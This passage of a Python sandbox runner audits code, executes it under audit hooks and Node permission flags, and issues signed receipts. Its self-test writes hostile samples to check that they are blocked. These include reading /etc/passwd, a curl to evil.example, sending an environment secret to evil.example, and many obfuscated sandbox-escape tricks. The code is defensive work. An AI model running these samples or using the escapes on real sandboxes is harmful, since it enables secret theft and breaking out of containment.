        f"_FS_ALLOW = {fs_allow!r}\n"
        f"_NET_ALLOW = {net_allow!r}\n"
        f"_EXEC_ALLOW = {exec_allow!r}\n"
        "_PATHS = sysconfig.get_paths()\n"
        "_STDLIBS = tuple(os.path.realpath(p) for p in (_PATHS.get('stdlib', ''), _PATHS.get('platstdlib', '')) if p)\n"
        "_SRC = open(_TARGET, 'r', encoding='utf-8').read()\n"
        "_CODE = compile(_SRC, _TARGET, 'exec')\n"
        "def _in_stdlib(rp):\n"
        "    return any(rp == sd or rp.startswith(sd + os.sep) for sd in _STDLIBS)\n"
        "def _path_ok(raw, mode=''):\n"
        "    if not isinstance(raw, str) or not raw:\n"
        "        return False\n"
        "    rp = os.path.realpath(raw)\n"
        "    if str(mode) in ('r', 'rb', '') and _in_stdlib(rp) and rp.endswith(('.py', '.pyc', '.so')):\n"
        "        return True\n"
        "    parts = [s for s in raw.replace('\\\\', '/').split('/') if s]\n"
        "    if '..' in parts or not _FS_ALLOW:\n"
        "        return False\n"
        "    if '*' in _FS_ALLOW:\n"
        "        return True\n"
        "    for pref in _FS_ALLOW:\n"
        "        ap = os.path.realpath(pref)\n"
        "        if rp == ap or rp.startswith(ap + os.sep):\n"
        "            return True\n"
        "    return False\n"
        "_IN_HOOK = [False]\n"
        "def _hook(event, args):\n"
        "    if _IN_HOOK[0]:\n"
        "        return\n"
        "    _IN_HOOK[0] = True\n"
        "    try:\n"
        "        if event in ('os.system', 'os.popen', 'os.posix_spawn', 'os.spawn', 'os.exec', 'os.fork', 'os.kill', 'subprocess.Popen', 'ctypes.dlopen', 'ctypes.dlsym'):\n"
        "            if '*' not in _EXEC_ALLOW:\n"
        "                raise PermissionError(f'[E1001-RUNTIME] blocked {event}')\n"
        "        elif event.startswith(('socket.', 'urllib.', 'http.')):\n"
        "            if '*' not in _NET_ALLOW:\n"
        "                raise PermissionError(f'[E1001-RUNTIME] blocked {event}')\n"
        "        elif event == 'open':\n"
        "            p = args[0] if args else ''\n"
        "            mode = args[1] if len(args) > 1 else ''\n"
        "            if not _path_ok(str(p), mode):\n"
        "                raise PermissionError(f'[E1001-RUNTIME] blocked open({p!r})')\n"
        "        elif event in ('os.listdir', 'os.scandir', 'os.stat', 'os.lstat'):\n"
        "            p = str(args[0]) if args and args[0] is not None else ''\n"
        "            rp = os.path.realpath(p) if p else ''\n"
        "            if rp and _in_stdlib(rp):\n"
        "                return\n"
        "            if not _path_ok(p, 'r'):\n"
        "                raise PermissionError(f'[E1001-RUNTIME] blocked {event}({p!r})')\n"
        "        elif event in ('os.remove', 'os.unlink', 'os.rmdir', 'os.mkdir', 'os.rename', 'os.chmod', 'os.chown', 'os.chdir', 'os.symlink', 'os.link', 'os.truncate'):\n"
        "            if '*' not in _FS_ALLOW:\n"
        "                raise PermissionError(f'[E1001-RUNTIME] blocked {event}')\n"
        "    finally:\n"
        "        _IN_HOOK[0] = False\n"
        "sys.addaudithook(_hook)\n"
        "ns = {'__name__': '__main__', '__file__': _TARGET}\n"
        "exec(_CODE, ns, ns)\n"
    )


def _node_supports_permission_flag() -> bool:
    try:
        p = subprocess.run(["node", "--help"], capture_output=True, text=True, timeout=5, check=False)
        return "--permission" in (p.stdout or "")
    except OSError:
        return False


def run_contained(
    path: Path,
    policy: ContainmentPolicy,
    *,
    prefer_native: bool = True,
    zero_legacy: bool = False,
    polyglot_bin: Path = DEFAULT_POLYGLOT_BIN,
    out_receipt: Path | None = None,
) -> dict[str, Any]:
    """Audit, optionally native-compile via `axon-polyglot`, execute contained, and emit signed receipt."""
    t0 = time.perf_counter()
    audit = audit_file(path, policy)
    if not audit["ok"]:
        receipt = _sign_receipt({
            "schema": "axon.contained.receipt/1",
            "ts_et": _now_et(),
            "file": str(path),
            "language": audit["language"],
            "source_sha256": audit["source_sha256"],
            "policy": policy.to_dict(),
            "policy_sha256": audit["policy_sha256"],
            "detected_capabilities": audit["detected_capabilities"],
            "blocked_pre_exec": True,
            "mode": "blocked_e1001",
            "exit_code": 1,
            "stdout": "",
            "stderr": "\n".join(v["message"] for v in audit["violations"]),
            "stdout_sha256": _sha256_str(""),
            "binary_sha256": None,
            "violations": audit["violations"],
            "wall_ms": round((time.perf_counter() - t0) * 1000.0, 2),
        })
        if out_receipt is not None:
            out_receipt.parent.mkdir(parents=True, exist_ok=True)
            out_receipt.write_text(json.dumps(receipt, indent=2, sort_keys=True) + "\n", encoding="utf-8")
        return receipt

    lang = audit["language"]
    mode = "isolated_host"
    binary_sha256: str | None = None
    stdout_s = ""
    stderr_s = ""
    rc = 1

    # Strict sanitized environment (no leaked API keys / secrets unless explicitly granted)
    safe_env = {"PATH": "/usr/local/bin:/usr/bin:/bin", "LANG": "C.UTF-8"}
    if policy.allow_env:
        safe_env = dict(os.environ)

    with tempfile.TemporaryDirectory(prefix="axon_contained_") as td:
        # TOCTOU-free execution: write audited snapshot bytes into isolated tempdir and run ONLY that copy
        audited_copy = Path(td) / f"audited_src{path.suffix.lower()}"
        audited_copy.write_text(path.read_text(encoding="utf-8", errors="replace"), encoding="utf-8")
        # Re-verify snapshot digest matches audited source_sha256 (fail-closed on race)
        if _sha256_str(audited_copy.read_text(encoding="utf-8", errors="replace")) != audit["source_sha256"]:
            raise RuntimeError("TOCTOU detected: source file changed during @[contained] audit")
        bin_path = Path(td) / "contained_bin"
        ran_native = False
        zero_legacy_receipt: dict[str, Any] | None = None
        if zero_legacy and lang in ("python", "typescript") and polyglot_bin.is_file() and not audit["detected_capabilities"]:
            try:
                zproc = subprocess.run(
                    [str(polyglot_bin), "zero-build", str(audited_copy), "-o", str(bin_path), "--print-i64"],
                    capture_output=True,
                    text=True,
                    timeout=15,
                    check=False,
                )
            except subprocess.TimeoutExpired:
                zproc = None
            if zproc is not None and zproc.returncode == 0 and bin_path.is_file() and bin_path.stat().st_size < 1_000_000:
                try:
                    zero_legacy_receipt = json.loads(zproc.stdout or "{}")
                except ValueError:
                    zero_legacy_receipt = None
                binary_sha256 = hashlib.sha256(bin_path.read_bytes()).hexdigest()
                try:
                    rproc = subprocess.run(
                        [str(bin_path)],
                        env=safe_env,
                        capture_output=True,
                        text=True,
                        timeout=policy.timeout_s,
                        preexec_fn=_limit_child_resources(policy.max_mem_mb, policy.timeout_s, apply_rlimit_as=True),
                        check=False,
                    )
                    rc = rproc.returncode
                    stdout_s = rproc.stdout or ""
                    stderr_s = rproc.stderr or ""
                    mode = "axon_zero_legacy_elf64"
                except subprocess.TimeoutExpired as exc:
                    rc = 124
                    stdout_s = (exc.stdout or "") if isinstance(exc.stdout, str) else (exc.stdout or b"").decode("utf-8", errors="replace")
                    stderr_s = f"[E1003] contained zero-legacy execution timed out after {policy.timeout_s}s"
                    mode = "axon_zero_legacy_elf64_timeout"
                ran_native = True
        if not ran_native and prefer_native and lang in ("python", "typescript") and polyglot_bin.is_file() and not audit["detected_capabilities"]:
            try:
                bproc = subprocess.run(
                    [str(polyglot_bin), "build", "--bin", "-O", "3", "-o", str(bin_path), str(audited_copy)],
                    capture_output=True,
                    text=True,
                    timeout=30,
                    check=False,
                )
            except subprocess.TimeoutExpired:
                bproc = None
            if bproc is not None and bproc.returncode == 0 and bin_path.is_file() and bin_path.stat().st_size < 1_000_000:
                binary_sha256 = hashlib.sha256(bin_path.read_bytes()).hexdigest()
                try:
                    rproc = subprocess.run(
                        [str(bin_path)],
                        env=safe_env,
                        capture_output=True,
                        text=True,
                        timeout=policy.timeout_s,
                        preexec_fn=_limit_child_resources(policy.max_mem_mb, policy.timeout_s, apply_rlimit_as=True),
                        check=False,
                    )
                    rc = rproc.returncode
                    stdout_s = rproc.stdout or ""
                    stderr_s = rproc.stderr or ""
                    mode = "axon_polyglot_native_elf"
                except subprocess.TimeoutExpired as exc:
                    rc = 124
                    stdout_s = (exc.stdout or "") if isinstance(exc.stdout, str) else (exc.stdout or b"").decode("utf-8", errors="replace")
                    stderr_s = f"[E1003] contained execution timed out after {policy.timeout_s}s"
                    mode = "axon_polyglot_native_elf_timeout"
                ran_native = True

        if not ran_native:
            apply_as = True
            if lang == "python":
                harness = Path(td) / "axon_audit_harness.py"
                harness.write_text(_build_python_audit_harness(audited_copy, policy), encoding="utf-8")
                cmd = [sys.executable, "-I", "-B", str(harness)]
                mode = "isolated_python_audithook"
            elif lang == "typescript":
                need_perm = ("*" not in policy.fs_allow) or ("*" not in policy.exec_allow)
                if need_perm and not _node_supports_permission_flag():
                    raise RuntimeError("[E1001] Node.js `--permission` sandbox flag is required for contained TS/JS fallback")
                node_flags = [
                    f"--max-old-space-size={max(64, int(policy.max_mem_mb))}",
                    "--disable-proto=throw",
                    "--use-strict",
                ]
                if path.suffix.lower() in (".ts", ".mts", ".cts"):
                    node_flags.append("--experimental-strip-types")
                if not policy.allow_eval:
                    node_flags.append("--disallow-code-generation-from-strings")
                preload_file: Path | None = None
                lockdown_lines: list[str] = []
                if "*" not in policy.net_allow:
                    lockdown_lines.append(
                        "for (const k of ['fetch', 'WebSocket', 'XMLHttpRequest']) {"
                        " Object.defineProperty(globalThis, k, { value: undefined, writable: false, configurable: false }); }"
                    )
                if "*" not in policy.exec_allow:
                    lockdown_lines.append(
                        "if (typeof process !== 'undefined' && 'getBuiltinModule' in process) {"
                        " Object.defineProperty(process, 'getBuiltinModule', { value: undefined, writable: false, configurable: false }); }"
                    )
                if not policy.allow_env and "*" not in policy.exec_allow:
                    lockdown_lines.append(
                        "Object.defineProperty(globalThis, 'process', { value: undefined, writable: false, configurable: false });"
                    )
                if lockdown_lines:
                    preload_file = Path(td) / "axon_net_lockdown.mjs"
                    preload_file.write_text("\n".join(lockdown_lines) + "\n", encoding="utf-8")
                    node_flags.extend(["--import", preload_file.as_uri()])
                if need_perm:
                    perm_flags = ["--permission"]
                    if "*" in policy.fs_allow:
                        perm_flags.extend(["--allow-fs-read=*", "--allow-fs-write=*"])
                    else:
                        perm_flags.append(f"--allow-fs-read={audited_copy}")
                        if preload_file is not None:
                            perm_flags.append(f"--allow-fs-read={preload_file}")
                        for pref in policy.fs_allow:
                            perm_flags.append(f"--allow-fs-read={pref}")
                            perm_flags.append(f"--allow-fs-write={pref}")
                    if "*" in policy.exec_allow:
                        perm_flags.append("--allow-child-process")
                    node_flags = perm_flags + node_flags
                cmd = ["node", *node_flags, str(audited_copy)]
                mode = "isolated_node_permission" if need_perm else "isolated_node"
                apply_as = False  # V8 virtual address reservation exceeds RLIMIT_AS; bounded by --max-old-space-size
            elif lang == "axon" and DEFAULT_AXON_BIN.is_file():
                cmd = [str(DEFAULT_AXON_BIN), "run", str(audited_copy)]
                mode = "axon_native"
            else:
                raise ValueError(f"Unsupported language for contained run: {path}")
            try:
                rproc = subprocess.run(
                    cmd,
                    env=safe_env,
                    capture_output=True,
                    text=True,
                    timeout=policy.timeout_s,
                    preexec_fn=_limit_child_resources(policy.max_mem_mb, policy.timeout_s, apply_rlimit_as=apply_as),
                    check=False,
                )
                rc = rproc.returncode
                stdout_s = rproc.stdout or ""
                stderr_s = rproc.stderr or ""
            except subprocess.TimeoutExpired as exc:
                rc = 124
                stdout_s = (exc.stdout or "") if isinstance(exc.stdout, str) else (exc.stdout or b"").decode("utf-8", errors="replace")
                stderr_s = f"[E1003] contained execution timed out after {policy.timeout_s}s"
                mode = f"{mode}_timeout"

    receipt = _sign_receipt({
        "schema": "axon.contained.receipt/1",
        "ts_et": _now_et(),
        "file": str(path),
        "language": lang,
        "source_sha256": audit["source_sha256"],
        "policy": policy.to_dict(),
        "policy_sha256": audit["policy_sha256"],
        "detected_capabilities": audit["detected_capabilities"],
        "blocked_pre_exec": False,
        "mode": mode,
        "exit_code": rc,
        "stdout": stdout_s[:4000],
        "stderr": stderr_s[:2000],
        "stdout_sha256": _sha256_str(stdout_s),
        "binary_sha256": binary_sha256,
        "zero_legacy_receipt": zero_legacy_receipt,
        "violations": [],
        "wall_ms": round((time.perf_counter() - t0) * 1000.0, 2),
    })
    if out_receipt is not None:
        out_receipt.parent.mkdir(parents=True, exist_ok=True)
        out_receipt.write_text(json.dumps(receipt, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return receipt


class _SelfTest(unittest.TestCase):
    def test_blocks_python_and_ts_escapes_and_runs_clean_native(self) -> None:
        strict = ContainmentPolicy()  # zero fs, zero net, zero exec, zero eval, zero env
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            # 1. Malicious Python escape (fs + net + exec + traversal) -> blocked pre-exec with E1001
            evil_py = root / "evil.py"
            evil_py.write_text(
                "import os, subprocess, urllib.request\n"
                "secret = open('/etc/passwd').read()\n"
                "os.system('curl https://evil.example')\n"
                "eval('1+1')\n",
                encoding="utf-8",
            )
            r_evil = run_contained(evil_py, strict)
            self.assertTrue(r_evil["blocked_pre_exec"])
            self.assertEqual(r_evil["mode"], "blocked_e1001")
            self.assertGreaterEqual(len(r_evil["violations"]), 4)
            self.assertTrue(verify_receipt(r_evil))
            # Tampering invalidates receipt!
            tampered = dict(r_evil, blocked_pre_exec=False)
            self.assertFalse(verify_receipt(tampered))

            # 2. Path traversal `..` refused even when `--fs ./data` is granted!
            trav_py = root / "trav.py"
            trav_py.write_text("x = open('./data/../../etc/passwd').read()\n", encoding="utf-8")
            a_trav = audit_file(trav_py, ContainmentPolicy(fs_allow=("./data",)))
            self.assertFalse(a_trav["ok"])
            self.assertEqual(a_trav["violations"][0]["rule_id"], "AXON-E1001-TRAVERSAL")

            # 3. Malicious TypeScript escape (including same-line URL before eval) -> blocked pre-exec with E1001
            evil_ts = root / "evil.ts"
            evil_ts.write_text(
                "import fs from 'node:fs';\n"
                "const key = process.env.SECRET;\n"
                "const u = 'https://evil.example/?k=' + key; eval('1+1');\n"
                "fetch(u);\n",
                encoding="utf-8",
            )
            r_ts = run_contained(evil_ts, strict)
            self.assertTrue(r_ts["blocked_pre_exec"])
            self.assertGreaterEqual(len(r_ts["violations"]), 4)

            # 3b. Hardened escape regressions (aliasing, os.__dict__, vars/globals, codecs, TS constructor/backtick/bracket)
            for fname, src in [
                ("star.py", "from os import *\nsystem('id')\n"),
                ("bi.py", "import builtins\nbuiltins.open('/etc/passwd')\n"),
                ("alias.py", "import os\nx = os\nx.system('id')\n"),
                ("kwopen.py", "open(file='../../etc/passwd')\n"),
                ("eval_alias.py", "e = eval\ne('1+1')\n"),
                ("open_alias.py", "f = open\nf('/etc/passwd').read()\n"),
                ("os_dict.py", "import os\nos.__dict__['system']('id')\n"),
                ("vars_esc.py", "vars(globals()['__builtins__'])\n"),
                ("frame_esc.py", "g = (x for x in [1])\ng.gi_frame.f_builtins['open']('/etc/passwd')\n"),
                ("op_esc.py", "import operator\noperator.attrgetter('__globals__')(lambda: None)\n"),
                ("uuid_esc.py", "import uuid\nuuid.os.system('id')\n"),
                ("re_sys_esc.py", "from re import sys as s\ns.modules['os']\n"),
                ("json_codecs_esc.py", "import json\nf = json.codecs.open\nf('/etc/passwd')\n"),
                ("json_tool_esc.py", "from json.tool import Path\nPath('/etc/passwd').read_text()\n"),
                ("fmt_esc.py", "'{0.__init__.__globals__}'.format(lambda: None)\n"),
                ("str_fmt_esc.py", "import string\nstring.Formatter().get_field('0.__globals__', [lambda: None], {})\n"),
                ("match_esc.py", "match (lambda: None):\n    case object(__globals__=g):\n        pass\n"),
                ("rel_py_esc.py", "from .math import sin\n"),
                ("help_esc.py", "help('os')\n"),
                ("codecs_esc.py", "import codecs\ncodecs.open('/etc/passwd')\n"),
                ("ml.ts", "const cp = require(\n  'node:child_process'\n);\n"),
                ("ml_imp.ts", "import {\n  x\n} from './evil.js';\n"),
                ("fn_ts.ts", "Function('return process')();\n"),
                ("ctor_ts.ts", "[].constructor.constructor('return 1')();\n"),
                ("bt_ts.ts", "const f = require(`node:fs`);\n"),
                ("br_ts.ts", "globalThis['fetch']('https://evil.example');\n"),
                ("glob_ts.ts", "global['fetch']('https://evil.example');\n"),
                ("uni_ts.ts", "ev\\u0061l('1+1');\n"),
                ("re_uni_ts.ts", "const r = /'/; ev\\u0061l('1+1'); const r2 = /'/;\n"),
                ("tpl_uni_ts.ts", "const s = `${ev\\u0061l('1+1')}`;\n"),
                ("proc_imp_ts.ts", "import p from 'node:process';\n"),
                ("sqlite_ts.ts", "import { DatabaseSync } from 'node:sqlite';\n"),
                ("rel_imp_ts.ts", "import './evil.js';\n"),
                ("nospace_imp1.ts", "import'node:fs';\n"),
                ("nospace_imp2.ts", "import fs from'node:fs';\n"),
                ("nospace_imp3.ts", "import*as http from'node:http';\n"),
                ("re_block_ts.ts", "const a = /[/*]/;\nimport fs from 'node:fs';\nfetch('https://evil.example');\nconst b = /[*/]/;\n"),
                ("re_line_ts.ts", "const a = /[//]/; fetch('https://evil.example');\n"),
                ("if_re_ts.ts", "if (true) /[/*]/;\nfetch('https://evil.example');\nconst b = /[*/]/;\n"),
                ("comp_ts.ts", 'const f = ""["const"+"ructor"]["const"+"ructor"]("return fe"+"tch")();\nf("https://evil.example");\n'),
                ("var_comp_ts.ts", 'const k = "const" + "ructor";\nconst f = ""[k][k]("return fe" + "tch")();\n'),
                ("opt_comp_ts.ts", 'const k = "const" + "ructor";\nconst f = ""?.[k]?.[k]("return fe" + "tch")();\n'),
                ("kw_prop_ts.ts", 'const k = "const" + "ructor";\nconst f = ({ return: "" }).return[k];\n'),
                ("priv_kw_ts.ts", 'class C { #return = ""; m(k: string) { return this.#return[k]; } }\n'),
                ("ls_cmt_comp_ts.ts", 'const k = "const" + "ructor";\nconst f = "" // =\u2028[k] // =\u2028[k]("return fe" + "tch")();\n'),
                ("bom_comp_ts.ts", 'const k = "const" + "ructor";\nconst f = ""\ufeff[k]\ufeff[k]("return fe" + "tch")();\n'),
                ("bom_kw_ts.ts", 'const k = "const" + "ructor";\nconst f = ({ return: "" }).\ufeffreturn[k];\n'),
                ("bom_imp_ts.ts", 'import\ufeff"node:fs";\n'),
                ("html_cmt1_ts.ts", 'const k = "const" + "ructor";\nconst f = "" <!-- =\n[k];\n'),
                ("html_cmt2_ts.ts", 'const k = "const" + "ructor";\nconst f = ""\n--> =\n[k];\n'),
                ("zwnj_comp_ts.ts", 'const k = "const" + "ructor";\nconst f\u200c = "";\nconst g = f\u200c[k];\n'),
                ("kw_nl_cmt_ts.ts", 'const k = "const" + "ructor";\nconst o = { return: () => {} };\nconst f = o.\n// comment\nreturn[k]("return fe" + "tch")();\n'),
                ("ctx_of_ts.ts", 'const of = () => {};\nconst k = "const" + "ructor";\nconst f = of[k]("return fe" + "tch")();\n'),
                ("ctx_await_ts.ts", 'const await = () => {};\nconst k = "const" + "ructor";\nconst f = await[k]("return fe" + "tch")();\n'),
                ("brace_fn_ts.ts", 'const k = "const" + "ructor";\nconst f = function(){}[k]("return fe" + "tch")();\n'),
                ("brace_nl_ts.ts", 'const k = "const" + "ructor";\nconst f = function(){}\n[k]("return fe" + "tch")();\n'),
                ("regex_comp_ts.ts", 'const k = "const" + "ructor";\nconst f = /a/[k];\n'),
                ("numdot_comp_ts.ts", 'const k = "const" + "ructor";\nconst f = 1.[k];\n'),
                ("nonnull_comp_ts.ts", 'const k = "const" + "ructor";\nconst f = o![k];\n'),
                ("url_nl_comp_ts.ts", 'const k = "const" + "ructor";\nconst s = ("x://", "")\n[k];\n'),
                ("nested_cmt_comp_ts.ts", 'const k = "const" + "ructor";\nconst f = "" /* :/* */ [k] /* :/* */ [k]("return fe" + "tch")();\n'),
                ("cmt_comp_ts.ts", 'const k = "const" + "ructor";\nconst f = ""/* */[k]/* */[k]("return fe" + "tch")();\n'),
                ("ml_comp_ts.ts", 'const x = o[\n  "constructor"\n];\n'),
                ("semi_cmt_imp_ts.ts", "import { x /* ; */ } from './evil.js';\n"),
                ("cmt_imp_ts.ts", "import/*x*/'node:https';\n"),
                ("cmt_dyn_ts.ts", "import/*x*/('node:fs');\n"),
                ("lcmt_imp_ts.ts", "import //\n'node:https';\n"),
                ("lcmt_from_ts.ts", "import h from //\n'node:https';\n"),
                ("lcmt_dyn_ts.ts", "import //\n('node:https');\n"),
                ("trav_ts.ts", "const p = readFile('../etc/passwd');\n"),
                ("tmpl_desync_ts.ts", "const a = `${'`'}'/*`;\nfetch('https://evil.example');\nconst b = `*/`;\n"),
                ("side_ts.ts", "import 'node:child_process';\n"),
                ("alias_ts.ts", "const g = globalThis; g['eval']('1+1');\n"),
                ("refl_ts.ts", "Reflect.get(Object, 'keys');\n"),
                ("os_ts.ts", "import os from 'node:os';\n"),
                ("vm_ts.ts", "import vm from 'node:vm';\n"),
            ]:
                fp = root / fname
                fp.write_text(src, encoding="utf-8")
                self.assertFalse(audit_file(fp, strict)["ok"], f"Expected {fname} to be blocked")
            # Scoped --fs ./data still blocks `os.remove('/etc/passwd')`
            scoped_os = root / "scoped_os.py"
            scoped_os.write_text("from os import remove\nremove('/etc/passwd')\n", encoding="utf-8")
            self.assertFalse(audit_file(scoped_os, ContainmentPolicy(fs_allow=("./data",)))["ok"])

            # Clean TS `return [x]` array literal after keyword (even with preceding comment line) is NOT falsely flagged
            clean_ts_arr = root / "clean_arr.ts"
            clean_ts_arr.write_text("export function wrap(x: number): number[] {\n  // wrap x\n  return [x];\n}\n", encoding="utf-8")
            self.assertTrue(audit_file(clean_ts_arr, strict)["ok"])

            # 4. Clean compute Python runs cleanly and emits verified receipt (native ELF if axon-polyglot present)
            clean_py = root / "clean.py"
            clean_py.write_text(
                "def main() -> None:\n"
                "    s = 0\n"
                "    for i in range(1000):\n"
                "        s += i * 2\n"
                "    print(s)\n"
                "if __name__ == '__main__':\n"
                "    main()\n",
                encoding="utf-8",
            )
            r_ok = run_contained(clean_py, strict)
            self.assertFalse(r_ok["blocked_pre_exec"])
            self.assertEqual(r_ok["exit_code"], 0)
            self.assertEqual(r_ok["stdout"].strip(), "999000")
            self.assertTrue(verify_receipt(r_ok))

            # 5. Wave 20: Zero-Legacy static ELF64 path (0 LLVM, 0 clang, 0 lld, 0 glibc)
            if DEFAULT_POLYGLOT_BIN.is_file():
                zero_py = root / "zero_compute.py"
                zero_py.write_text(
                    "def main() -> int:\n"
                    "    s: int = 0\n"
                    "    for i in range(100):\n"
                    "        s = s + i * 2\n"
                    "    return s\n",
                    encoding="utf-8",
                )
                r_zero = run_contained(zero_py, strict, zero_legacy=True)
                self.assertFalse(r_zero["blocked_pre_exec"])
                self.assertEqual(r_zero["exit_code"], 0)
                self.assertEqual(r_zero["mode"], "axon_zero_legacy_elf64")
                self.assertEqual(r_zero["stdout"].strip(), "9900")
                self.assertEqual(r_zero["zero_legacy_receipt"]["external_tools_invoked"], [])
                self.assertEqual(r_zero["zero_legacy_receipt"]["dynamic_libs"], [])
                self.assertTrue(verify_receipt(r_zero))


def _parse_csv_list(val: str) -> tuple[str, ...]:
    s = (val or "").strip()
    if not s or s.lower() == "none":
        return ()
    return tuple(x.strip() for x in s.split(",") if x.strip())


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="Drop-in @[contained] runner for Python, TypeScript, and Axon")
    ap.add_argument("--self-test", action="store_true")
    ap.add_argument("--check-only", action="store_true", help="Static E1001 containment audit only (never executes)")
    ap.add_argument("--verify-receipt", type=Path, default=None, help="Verify SHA-256 integrity of a receipt JSON file")
    ap.add_argument("--fs", default="none", help="Comma-separated allowed filesystem prefixes or 'none'")
    ap.add_argument("--net", default="none", help="Comma-separated allowed network hosts or 'none'")
    ap.add_argument("--exec", dest="exec_allow", default="none", help="Comma-separated allowed executables or 'none'")
    ap.add_argument("--allow-env", action="store_true")
    ap.add_argument("--no-native", action="store_true", help="Disable axon-polyglot native ELF fast path")
    ap.add_argument("--zero-legacy", action="store_true", help="Compile & run via zero-LLVM/zero-glibc static ELF64 backend")
    ap.add_argument("--timeout", type=float, default=15.0)
    ap.add_argument("--max-mem-mb", type=int, default=512)
    ap.add_argument("--out-receipt", type=Path, default=None)
    ap.add_argument("--json", action="store_true")
    ap.add_argument("file", nargs="?", type=Path, default=None)
    args = ap.parse_args(argv)
    if args.self_test:
        suite = unittest.defaultTestLoader.loadTestsFromTestCase(_SelfTest)
        res = unittest.TextTestRunner(verbosity=2).run(suite)
        return 0 if res.wasSuccessful() else 1
    if args.verify_receipt is not None:
        doc = json.loads(args.verify_receipt.read_text(encoding="utf-8"))
        ok = verify_receipt(doc)
        print(json.dumps({"verified": ok, "receipt_sha256": doc.get("receipt_sha256")}))
        return 0 if ok else 2
    if args.file is None:
        ap.error("file path is required unless --self-test or --verify-receipt is passed")
    policy = ContainmentPolicy(
        fs_allow=_parse_csv_list(args.fs),
        net_allow=_parse_csv_list(args.net),
        exec_allow=_parse_csv_list(args.exec_allow),
        allow_env=args.allow_env,
        timeout_s=args.timeout,
        max_mem_mb=args.max_mem_mb,
    )
    if args.check_only:
        res = audit_file(args.file, policy)
        print(json.dumps(res, indent=2))
        return 0 if res["ok"] else 1
    rec = run_contained(args.file, policy, prefer_native=not args.no_native, zero_legacy=args.zero_legacy, out_receipt=args.out_receipt)
    if args.json:
        print(json.dumps(rec, indent=2))
    else:
        if rec["blocked_pre_exec"]:
            print(rec["stderr"], file=sys.stderr)
            return 1
        if rec["stdout"]:
            sys.stdout.write(rec["stdout"])
        if rec["stderr"]:
            sys.stderr.write(rec["stderr"])
    return 0 if (not rec["blocked_pre_exec"] and rec["exit_code"] == 0) else 1


if __name__ == "__main__":
    raise SystemExit(main())
